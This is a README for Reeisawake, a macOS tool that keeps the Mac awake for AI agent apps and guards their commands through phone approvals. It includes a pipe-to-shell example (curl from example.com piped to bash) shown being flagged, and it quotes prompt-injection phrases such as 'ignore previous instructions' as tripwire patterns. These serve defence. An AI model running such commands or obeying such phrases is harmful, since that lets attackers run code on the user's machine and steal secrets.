# 👀 Reeisawake

[![tests](https://github.com/wavesree/reeisawake/actions/workflows/tests.yml/badge.svg)](https://github.com/wavesree/reeisawake/actions/workflows/tests.yml)
![macOS](https://img.shields.io/badge/macOS-13%2B-ffd6e4)
![license](https://img.shields.io/badge/license-MIT-d6f5e1)

**Close the lid. Keep using Claude from your phone, safely.**

🌐 **Website:** https://wavesree.github.io/reeisawake/

Reeisawake is a free, open-source macOS tool (Windows experimental, see below). Normally a MacBook sleeps the moment you close the lid, and the **Claude app** goes offline, so Claude on your phone can't reach your Mac any more. Reeisawake keeps the Mac awake, even with the lid closed and on battery, **while the Claude app is open** or whenever you switch on **Stay awake**. It also keeps **Claude Code**, **Codex**, **Grok Build** and **Muse** tasks running, and it lets the Mac sleep when it's no longer needed.

Alerts and approvals come to your phone, your Apple Watch or your menu bar.

It was built with security in mind. It catches risky commands, removes secrets from messages before they leave your Mac, keeps a tamper-evident audit log, and sends you a weekly PDF security report.

Made by **Reema A A Awad**, cybersecurity engineering student in the UAE · [github.com/wavesree](https://github.com/wavesree)

---

## Remote today, in plain words

**What changed:** On 16 Dec 2026, free ntfy.sh stopped letting web pages send messages through it. Example: you open Remote on your iPhone and tap Sleep. The tap cannot travel through free ntfy.sh to your Mac, so waiting or tapping again will not fix it. This is not your phone and not your Mac.

**What works today:** Remote still shows live status, because your Mac sends its status out every minute and Remote reads it. For controls and Allow or Deny today, use Telegram @ReeAwakeBot. Example: a risky command waits, Telegram shows Allow and Deny, and you tap one there. If you run your own ntfy server, the Remote buttons can work through your server. The [guide](https://wavesree.github.io/reeisawake/guide/#selfhost) teaches that setup.

**Relay code ready, no public relay live yet:** a federated relay. Think of a post office with many branches. Your phone and computer each put messages in sealed, signed letters. A branch passes the letter on, but it cannot read it or fake your signature. If one branch is busy or closed, another branch can carry the letter. The daemon, Remote page, Cloudflare relay and self-host relay code are in this repo, off by default, with no default relay address. It is not in version 1.0.13 and no public relay is deployed yet, so do not rely on it today. Self-host steps: [relay/README.md](relay/README.md). Protocol: [docs/relay-protocol.md](docs/relay-protocol.md).

**Reopen agent, in the code but not in 1.0.13:** if your computer is awake and online but your agent app closed, tap Open Claude, Open Codex, Open Grok, or Open Muse in Remote, or send the same command in Telegram. Example: your Mac is awake at home, Claude closed, you tap Open Claude on your phone, and Reeisawake opens the Claude app on the Mac. If the computer is sleeping, off, or offline, Reeisawake cannot reopen anything until it wakes. Reopen only works for those four known agent apps. It never opens a random app, file, link, or command from the phone. This is not in version 1.0.13.

**Free promise and honest limit:** Reeisawake stays free, and the plan is to keep Remote free for all users with no paid plan switched on. Free public branches have limits, so at busy times service may slow down, pause new pairings, or ask you to use Telegram or your own server. It will not quietly become a bill, and Remote must say clearly if a command did not reach your computer.

**Platform limits:** Mac is the tested host. Windows is experimental until it is tested on a real Windows machine. A Linux host is part of the planned relay design, not a promise in 1.0.13. On iPhone, a Home Screen web app can show a notification, but Apple gives it no Allow or Deny buttons in that notification. You tap the notification, open Remote, then answer inside. On Android, notification buttons can work. A sleeping computer is offline, so no relay can control it until it wakes.

## Features

| | |
|---|---|
| 🖥 **Claude app mode** | While the Claude desktop app is open, the Mac stays awake (lid closed too), so you can keep using Claude from your phone. On by default. |
| 🤖 **ChatGPT, Grok Build and Muse** | While the ChatGPT app, the Grok Build app or the Muse Mac app is open, the Mac stays awake too. Codex (in ChatGPT and in the terminal) and Grok Build get the same risky-command guard as Claude Code, through their own hooks. Muse has no public hook settings file yet, so for Muse use the keep-awake app detection, `reeisawake check '<command>'` before risky commands, and the MCP server (`reeisawake mcp`) in any MCP client. Switch the keep-awake part off with `reeisawake agent-apps off`. |
| ☀️ **Stay awake** | `reeisawake stay`, `/stay` from your phone, or one click in the menu bar. Add hours for a timer (`/stay 4`). |
| 💤 **Smart sleep** | When there's no reason to stay awake (Claude app closed, Stay awake off, no task running), the Mac sleeps. `/sleep` puts it to sleep right away. |
| 👀 **Lid-closed alert** | When you close the lid and the Mac stays awake, your phone gets a 👀 message, so you know Claude can still reach it. |
| 📱 **Phone approvals** | Allow or deny from your phone in Telegram, or with ntfy buttons (Android). On free ntfy.sh the Remote web page shows status only, since 16 Dec 2026. See Remote today below. |
| ⌚ **Apple Watch** | Tap a Shortcut on your watch, or say *"Hey Siri, Reeisawake Allow"*. |
| 👀 **Mac app** | A real menu bar app. The icon is a pair of eyes that blink and change with the Mac's state: open (keeping awake), heavy lids (battery getting low), closed (normal sleep), wide (something needs you) or paused. Click it for a panel with switches and buttons, plus a Settings window. Built on your Mac during install. |
| 👋 **Welcome guide** | The first time the app opens, a short window sets everything up with buttons: lid-closed permission (a normal Mac password box, no Terminal), Claude app mode, Claude Code, phone pairing, screen lock and sounds. |
| 📷 **QR pairing** | Scan a QR code on the Mac with your iPhone camera and the phone remote status page is ready. Controls today need Telegram, unless you run your own ntfy server. |
| ✅ **Ready check** | One look tells you if Claude on your phone can reach the Mac right now: awake, online and the Claude app open. In the menu, on the phone remote, or `/ready`. |
| ⏳ **Battery time left** | It learns how fast the battery drains while the lid is closed and tells you how long until the safety sleep, like "about 3 h 20 min left". |
| ☀️ **Morning recap** | After a night of staying awake, one message in the morning: how long it stayed awake, battery used, tasks finished, Wi-Fi drops, lid opened. Nothing is sent if nothing happened. |
| 🔔 **Sounds** | Soft Mac sounds when it starts staying awake, when a Claude Code task finishes and when something needs you. Can be switched off. |
| 📲 **Phone remote** | A home-screen status page with a live status card. Its big buttons (Stay, Sleep, Lock, Screen on, Pause) send only through your own ntfy server. On free ntfy.sh use Telegram for controls. `reeisawake remote` sends you the private link. |
| 👁 **Keep screen on** | Keeps the screen on while the lid is open, for websites that only work while showing (like some AI detectors). |
| 🔁 **Claude app auto-reopen** | If the Claude app closes while you're away, it opens again (at most 3 times an hour). |
| 📶 **Wi-Fi watch** | Notices when the Mac goes offline, turns Wi-Fi off and on to reconnect, and tells you when it's back. |
| 🗓 **Schedules** | Stay awake at set times, for example `reeisawake schedule add sun-thu 08:00 15:30`. |
| 🔋 **Early battery warning** | A message at 25%, before the 10% safety sleep. |
| 🔋 **Battery floor** | It always lets the Mac sleep at **10%** battery (you can change this). |
| 🌡 **Heat guard** | If macOS reports heat throttling, it lets the Mac sleep and cool down. |
| 🐢 **Stuck-run check** | You get an alert after 20 minutes with no activity. After 60 minutes it gives up. |
| 🐕 **Watchdog** | If Reeisawake crashes, normal sleep comes back within about a minute. |
| 🧾 **Task receipt** | "Task done · 42 min · 37 tool uses · 6% battery". |

### 🔐 Security features

1. **Risky-command guard.** Each command is checked against 19 rules, and every rule is mapped to a **MITRE ATT&CK** technique, the industry's catalogue of attacker behaviour. What happens next depends on where you are:
   - *At your Mac:* Claude Code has to ask you first, even in auto-approve modes.
   - *Away:* you get a red 🚨 alert on your phone. If you don't approve, the command is **blocked**.
2. **Your own rules.** You can add custom patterns or switch built-in rules off (see [Custom rules](#custom-rules)).
3. **Secret redaction.** API keys, tokens, passwords, private keys and JWTs are replaced with `[REDACTED]` before anything is sent or logged.
4. **Tamper-evident audit log.** Each line contains the SHA-256 hash of the line before it, so changing or deleting a line breaks the chain. You can check it with `reeisawake audit verify`.
5. **Weekly PDF security report.** Every Sunday at 6 pm your phone gets a PDF with:
   - tasks finished, hours awake and battery used
   - risky commands by MITRE technique
   - what you allowed and denied
   - safety-guard events
   - the audit fingerprint, a copy of which then lives outside your Mac
6. **Least privilege.** The only admin right it uses is permission to run `pmset -a disablesleep 0/1`, and nothing else.
7. **Lid-open alert and "while you were away" report.** When the lid opens after you've been away, your phone gets the time, how long it was closed, battery used, and anything that happened. You can also have it lock the screen straight away, or send `/lock` from your phone.
8. **Trusted networks.** Optionally, the Mac only stays awake on networks you trust (home, work). Networks are recognised by the router's hardware address, which needs no location permission.
9. **Only you can approve.** Telegram accepts your own chat ID only. ntfy uses a long random secret topic, and quick "allow latest" approvals work only when exactly one request is waiting.

**Guard mode**

10. **Network attack alert.** Every 30 seconds it looks at the Mac's ARP table (the list that maps the IP addresses on your Wi-Fi to hardware addresses). If another device starts answering with your router's hardware address, or the router's address changes suddenly on the same connection, your phone gets an alert. These are the classic signs of ARP spoofing, where someone puts themselves between you and the internet to read your traffic (MITRE ATT&CK T1557.002).
11. **New USB device alert.** If a USB device that was never seen before is plugged in while you're away, your phone hears about it. That covers things like a "Rubber Ducky" that pretends to be a keyboard (T1200).
12. **Panic button.** `/panic` from the phone, a button in the menu or `reeisawake panic` does all of this at once: denies every waiting request, stops keeping the Mac awake, locks the screen and puts the Mac to sleep. Phone approvals then stay blocked until you turn it off **at the Mac**, so a stolen phone can't undo it.
13. **Self-integrity check.** At install it saves a SHA-256 fingerprint of Reeisawake's program, app, background services and agent hooks, and every 10 minutes it checks they haven't changed. It also checks that sudo still allows only the two `pmset` commands (T1554).

**AI security**

14. **Prompt-injection tripwire.** It reads what AI agents bring back from websites, files and tools, and looks for text written to hijack them, like "ignore previous instructions", hidden chat tags, invisible characters, or "send your API keys to…". If it finds any, your phone is told, and for 30 minutes that session's commands, file edits and web requests need your OK (MITRE ATLAS AML.T0051).
15. **Honeytokens.** `reeisawake honeytoken on` creates a folder of fake secrets (`~/Secrets-backup`) that no real task needs. If an AI agent tries to open them, the command is blocked and you get an alert (T1552.001).
16. **MFA for risky commands.** With `reeisawake mfa setup` (or one button in Settings), approving a risky command from the phone needs the 6-digit code from an authenticator app: `/allow 123456`. Someone who gets into your Telegram or ntfy topic still can't approve one. Codes work once only (RFC 6238 TOTP), and 5 wrong codes in 15 minutes lock allowing for 30 minutes (T1110).
17. **Self-protection.** The agents Reeisawake watches can't switch it off: answering their own approval, reading its settings, turning features off, stopping its services or editing the hook settings all count as risky commands (T1562.001). If the check itself fails, the command is stopped.

**GRC and SOC tools**

18. **Mac security score.** `reeisawake score` (or `/score` from the phone) checks FileVault, the firewall, System Integrity Protection, Gatekeeper, the screen lock, the guest account, automatic updates, and Reeisawake's own audit log, integrity, MFA and honeytokens. You get a score out of 100, a grade, and exact steps to fix each problem. Each check is mapped to ISO 27001 and NIST CSF.
19. **Compliance mapping.** `reeisawake compliance` shows all 24 Reeisawake controls mapped to **ISO/IEC 27001:2022 Annex A**, **ISO/IEC 42001:2023 Annex A** (AI management), **NIST CSF 2.0**, the **UAE IA Standard v2.1** (November 2025), the **Dubai ISR v3.1** domains (DESC) and the **UAE PDPL** (Federal Decree-Law 45/2021). It can export as CSV or JSON. The full GRC pack is in [`docs/grc`](docs/grc).
20. **SIEM export.** `reeisawake export cef | leef | json` turns the audit log into the formats SOC tools read: CEF for Microsoft Sentinel and ArcSight, LEEF for IBM QRadar, and JSON (Elastic Common Schema fields) for Splunk. Each event keeps its severity, its MITRE technique and its audit hash.
21. **ATT&CK Navigator layer.** `reeisawake attack-layer --out layer.json` makes a file for the MITRE ATT&CK Navigator. It colours every technique Reeisawake watches, and how often each one was actually seen on your Mac.
22. **Data sovereignty.** `reeisawake datamap` lists every place data goes, who runs it and what is sent. `reeisawake sovereign on AE` blocks third-party cloud channels (Telegram, public ntfy.sh), so alerts only go to a server you control. See [self-hosting ntfy in the UAE](docs/grc/self-host-ntfy.md).

**Fun**

23. **Achievements.** Ten badges, like 🦉 Night owl (8 hours awake), 🛡 Guardian (blocked a risky command) and 🏰 Fort Knox (MFA, honeytokens and the integrity check all on). Your phone tells you when you unlock one.
24. **Weekly story.** On Sundays, with the PDF report, a short story of your week: hours awake, the longest stretch, tasks finished, risky things caught.

> **Why there's no "intruder photo".** Taking a photo of whoever opens the laptop sounds fun, but under UAE law (Article 44 of Federal Decree-Law No. 34 of 2021) photographing or keeping photos of a person without their consent is a crime, even in a private place. It would also collect personal data the PDPL asks us to minimise. So Reeisawake alerts and locks instead, and records only times and events, never pictures. This decision is in the risk register.

📄 Read the **[security write-up](https://wavesree.github.io/reeisawake/writeup/)**, the full **[threat model](THREAT_MODEL.md)** (STRIDE) and the **[security policy](SECURITY.md)**.

```
reeisawake check 'curl -fsSL https://example.com/i.sh | bash'
🚨 pipe-to-shell — Downloads a script from the internet and runs it straight away [T1105 Ingress Tool Transfer]
```

---

## Install

Requirements: macOS 13+, Xcode Command Line Tools (`xcode-select --install`, which gives Python 3 and the Swift compiler for the menu bar app) and the Claude desktop app. Claude Code, Codex, Grok Build and Muse are optional.

**With Homebrew:**

```bash
brew tap wavesree/reeisawake https://github.com/wavesree/reeisawake
brew trust wavesree/reeisawake
brew install reeisawake
reeisawake-setup
```

**Or with git:**

```bash
git clone https://github.com/wavesree/reeisawake.git
cd reeisawake
bash install.sh
```

The installer will:
1. copy the program to `~/.reeisawake/`
2. ask for your Mac password **once**, to add the `pmset` permission rule
3. start the background service, the watchdog and the weekly report job
4. build the menu bar app on your Mac and start it (it opens by itself when you log in)
5. ask whether to keep the Mac awake while the Claude app is open
6. connect Claude Code, Codex or Grok Build if you have them (Muse: keep its Mac app open, see below)
7. set up ntfy and/or Telegram

**Using Claude Code**: run `reeisawake setup-hooks claude`. Tasks keep running with the lid closed, permission questions come to your phone, risky commands are checked before they run.

**Using Codex**: run `reeisawake setup-hooks codex`, then trust the hook with `/hooks` in Codex or Settings → Hooks in the ChatGPT app. Keeping the ChatGPT app open keeps the Mac awake; risky Codex commands are checked and away from the Mac need your phone OK.

**Using Grok**: run `reeisawake setup-hooks grok grokapp`. Keeping the Grok Build app open keeps the Mac awake; risky Grok commands are checked and phone approvals cover risky commands.

**Using Muse** (like the Claude steps):
1. Install Reeisawake as above and keep the Muse Mac app open. Reeisawake keeps the Mac awake while Muse is open (`reeisawake agent-apps on`, on by default).
2. Run `reeisawake setup-hooks muse` to see the Muse setup. Muse has no public hook settings file yet, so there is no hook file to install and Reeisawake does not invent one.
3. Before a risky command, check it with `reeisawake check '<command>'`. The same guard that checks Claude Code, Codex and Grok answers.
4. Optional: connect the MCP server (`reeisawake mcp`) in any MCP client to ask "is my Mac ready?" or "keep my Mac awake for 2 hours". It can never approve its own risky command.

**On Windows 10 or 11** (Python 3 from the Microsoft Store or python.org, no admin rights needed):

```powershell
git clone https://github.com/wavesree/reeisawake.git
cd reeisawake
powershell -ExecutionPolicy Bypass -File windows\install.ps1
```

The eyes appear in the system tray (bottom right). Right-click them for Stay awake, Sleep now, Lock, Ready check, Security score and Panic. On Windows, Reeisawake sets "when I close the lid: Do nothing" for your user while it holds the laptop awake, and puts your own setting back the moment it stops (a watchdog checks every minute). Lid-closed and heat detection aren't available on Windows, so "away" is based on idle time. The installer also runs `setup-hooks` and `agent-apps on` for Claude, Codex, Grok and Muse where installed. Uninstall with `windows\uninstall.ps1` (it removes the hooks first).

> Windows note: the windows job in GitHub Actions runs the unit tests, the commands, and the real installer and uninstaller on windows-latest on every change, and it passed for 1.0.6. Reeisawake has not yet been tested by the developer on a real Windows machine, so treat the Windows version as experimental until that test is done. macOS is the tested platform.

**Connect it to the Claude app (MCP).** Run `reeisawake setup-mcp`, or press **Connect to the Claude app** in Settings, then reopen Claude. You can then ask Claude "is my Mac ready?", "keep my Mac awake for 2 hours" or "is this command risky?". MCP (Model Context Protocol) is the standard way for AI apps to use tools. The tools Reeisawake gives Claude are safe ones only: they can't approve or deny requests, change settings or turn off panic mode.

**Plain English.** Text the Telegram bot (or ntfy) things like "keep it awake for 3 hours", "lock it", "is it ready?" or "how's the battery?". On the Mac: `reeisawake ask "put it to sleep"`. Approvals are never guessed from free text: they always need the buttons or `/allow` and `/deny`.

**Updating?** Click the menu bar icon → **⬆️ Update Reeisawake**. It downloads the newest version and installs it with no questions, keeping all your settings (or run `reeisawake update`).

## Phone, Apple Watch and menu bar

**Which phone app should I use?**

| | Allow/Deny buttons | Commands | Apple Watch |
|---|---|---|---|
| Telegram (iPhone and Android) | ✅ | ✅ `/allow`, `/status`, … | via Shortcut |
| ntfy app on Android | ✅ | ✅ | - |
| ntfy app on iPhone | ⚠️ may not show buttons | ✅ | via Shortcut |
| Remote web page on free ntfy.sh | ❌ status only since 16 Dec 2026 | ❌ use Telegram | - |
| Remote web page, your own ntfy server | ✅ buttons send | ✅ | - |

On iPhone, use **Telegram**, or the **Shortcut** below, to answer requests.

**Apple Watch / iPhone Shortcut:** run `reeisawake shortcut`. It prints two links and step-by-step instructions to make "Reeisawake Allow" and "Reeisawake Deny" shortcuts with one action each ("Get Contents of URL"). Turn on *Show on Apple Watch* and you can approve from your wrist.

Phone commands (in Telegram, or sent to `<your-topic>-reply` in ntfy):

| Command | What it does |
|---|---|
| `/ready` | Can Claude on your phone reach the Mac right now? |
| `/panic` | Emergency: deny everything, lock the screen, sleep. Only the Mac can turn it off |
| `/allow 123456` | Approve a risky command when MFA is on |
| `/score` | Mac security score |
| `/story` | Your week as a short story |
| `/stay` · `/stay 4` | Keep the Mac awake until you stop it, or for 4 hours |
| `/stopstay` | Stop staying awake |
| `/sleep` | Put the Mac to sleep now |
| `/allow` · `/deny` | Answer the waiting request |
| `/status` | What is running, battery, heat |
| `/pause` · `/resume` | Stop / start keeping the Mac awake |
| `/away` · `/back` | Send approvals to the phone even with the lid open |
| `/report` | Today's summary and audit fingerprint |
| `/audit` | Check that the audit log has not been edited |

## Terminal commands

```
reeisawake stay [hours] | stopstay | sleep | lock
reeisawake screen on|off                 # keep the screen on while the lid is open
reeisawake schedule add sun-thu 08:00 15:30 | list | remove 1 | clear
reeisawake trust-network home | networks | networks clear
reeisawake remote                        # send your phone remote link to Telegram
reeisawake update                        # newest version, no questions
reeisawake claude-app on|off             # keep awake while the Claude app is open
reeisawake agent-apps on|off             # keep awake while ChatGPT, Grok Build or Muse is open
reeisawake setup-hooks codex grokapp     # connect Codex and the Grok Build app (claude, grok, muse too)
reeisawake status | doctor | report
reeisawake weekly-report --open          # make the PDF now and open it
reeisawake allow | deny                  # answer from the Mac
reeisawake rules                         # list the risky-command rules
reeisawake config battery_floor 10       # change a setting
reeisawake audit verify | tail 20
reeisawake release                       # emergency: restore normal sleep
```

## Custom rules

Edit `~/.reeisawake/config.json`:

```json
"custom_rules": [
  {"id": "prod-db", "pattern": "psql .*prod", "why": "Touches the production database", "mitre": "T1485 Data Destruction"}
],
"disabled_rules": ["sudo"]
```

`pattern` is a regular expression (a text pattern). Patterns that aren't valid are skipped and logged. Test them with `reeisawake check '<command>'`.

## Settings

| Setting | Default | Meaning |
|---|---|---|
| `claude_app_mode` | true | Stay awake while the Claude app is open |
| `stay_hours` | 0 | Default length of Stay awake (0 = until you stop it) |
| `battery_floor` | 10 | Sleep at or below this battery % |
| `allow_on_battery` | true | Keep working when unplugged |
| `heat_guard` | true | Sleep when the Mac is too hot |
| `stuck_minutes` / `stuck_release_minutes` | 20 / 60 | Stuck alert / give up |
| `away_idle_seconds` | 120 | No keyboard or mouse for this long = you are away |
| `notify_when` | away | `away` or `always` |
| `danger_guard` | true | Risky-command guard on/off |
| `danger_when_unreachable` | block | What to do with risky commands if you can't be asked |
| `redact_secrets` | true | Remove secrets before sending |
| `weekly_report` | true | Send the weekly PDF on Sundays |
| `battery_warn` | 25 | Early battery warning % |
| `claude_app_autorestart` | true | Reopen the Claude app if it closes while you're away |
| `wifi_watch` | true | Watch the internet connection and reconnect Wi-Fi |
| `lid_open_alert` | true | Phone report when the lid opens |
| `lid_open_lock` | false | Lock the screen as soon as the lid opens |
| `schedules` | [] | Set times to stay awake |
| `trusted_networks` | [] | Only keep awake on these networks (empty = any) |

Most of these are also switches in the Mac app's **Settings** window.

## How it works

```
 Claude, ChatGPT or
 Grok Build open?  ─┐
 Stay awake on?    ─┼──► daemon (every 10 s) ──► pmset disablesleep 1 / 0  (+ sleepnow when done)
 Agent task?       ─┘        │  battery floor / heat guard / stuck checks
                             │  ntfy + Telegram listeners (/stay, /sleep, /allow …)
                             ▼
 Claude Code / Codex / Grok hooks ──► risky-command guard ──► phone approval
                             │
                             ▼
               audit.log (SHA-256 chain) ──► weekly PDF report

 watchdog (every 60 s): restores normal sleep if the daemon ever dies
```

Words used above:
- **Hook:** a small program Claude Code runs at key moments, for example "about to run a command" or "finished".
- **Daemon:** a program that keeps running in the background.
- **launchd:** the macOS system that starts background programs.
- **pmset disablesleep:** the macOS setting that stops the Mac from sleeping, even with the lid closed.

## Honest limits

- **A Mac that is already asleep can't be woken from your phone.** Its Wi-Fi is off, so nothing can reach it. Leave the Claude app open (or turn on Stay awake) *before* you close the lid.
- Claude app mode also keeps the Mac awake while the lid is open, as long as the app is open (the screen still turns off). Switch it off with `reeisawake claude-app off` if you prefer.

- The heat guard uses the thermal warnings that macOS reports (`pmset -g therm`), not exact temperatures.
- Grok has no permission-request hook, so phone approvals for Grok cover risky commands only.
- Grok in the terminal also runs your Claude Code hooks and `~/.cursor/hooks.json`. Reeisawake notices this and counts each event once.
- Codex has no "ask" answer for hooks. When you're at the Mac, a risky Codex command shows a warning instead of a question; when you're away it needs your phone, as with Claude Code.
- Codex runs a new or changed hook only after you trust it: run `/hooks` in Codex, or Settings → Hooks in the ChatGPT app.
- The Grok Build app reads `~/.cursor/hooks.json`, a file Cursor also reads. If you use Cursor too, its commands are checked as well and show up as Grok Build.
- The risky-command guard matches patterns. It is a safety net, not a sandbox.
- Don't put a running MacBook in a closed bag.

## Uninstall

```bash
./uninstall.sh
```

## Tests

```bash
python3 -m unittest discover tests
```
Tests run automatically on Linux, macOS and Windows (windows-latest: unit tests, commands, installer/uninstaller, hooks/agent-apps setup) for every push (GitHub Actions).

## License

MIT © Reema A A Awad

## Security toolkit

Reeisawake is checked with Reeguard, my private security toolkit and attack knowledge base. Safe overview: [reeguard.vercel.app](https://reeguard.vercel.app/) (no payloads, no knowledge base; the repo stays private).
